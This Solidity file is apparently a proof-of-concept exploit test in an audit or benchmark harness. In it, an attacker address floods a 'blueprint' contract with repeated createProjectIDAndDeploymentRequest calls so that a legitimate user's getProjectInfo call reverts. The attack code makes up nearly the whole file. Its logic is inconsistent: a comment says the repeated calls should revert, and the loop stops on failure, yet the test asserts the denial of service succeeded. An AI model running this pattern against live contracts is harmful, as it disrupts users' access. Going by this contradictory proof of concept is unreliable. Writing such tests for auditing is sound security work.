// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L11_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA11CE);
        address legitUser = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("dos-project");
        string memory prop = "base64Proposal";
        string memory url = "https://example.com";

        // Setup: attacker creates the project and first deployment request
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);

        // Probe before: getProjectInfo should succeed
        vm.prank(legitUser);
        bool okBefore = _probe(
            "getProjectInfo_dos",
            address(blueprint),
            abi.encodeWithSignature("getProjectInfo(bytes32)", pid)
        );
        assertTrue(okBefore, "probe before failed");

        // Attack: attempt to append more entries to deploymentIdList for same project.
        // This should revert because the project already exists (newProject guard).
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 100; i++) {
            (bool success, ) = address(blueprint).call(
                abi.encodeWithSignature(
                    "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                    pid,
                    prop,
                    url
                )
            );
            if (!success) break;
        }
        vm.stopPrank();

        // After attack, probe should revert (DoS)
        vm.prank(legitUser);
        bool okAfter = _probe(
            "getProjectInfo_dos",
            address(blueprint),
            abi.encodeWithSignature("getProjectInfo(bytes32)", pid)
        );
        assertFalse(okAfter, "DoS not achieved");
    }
}
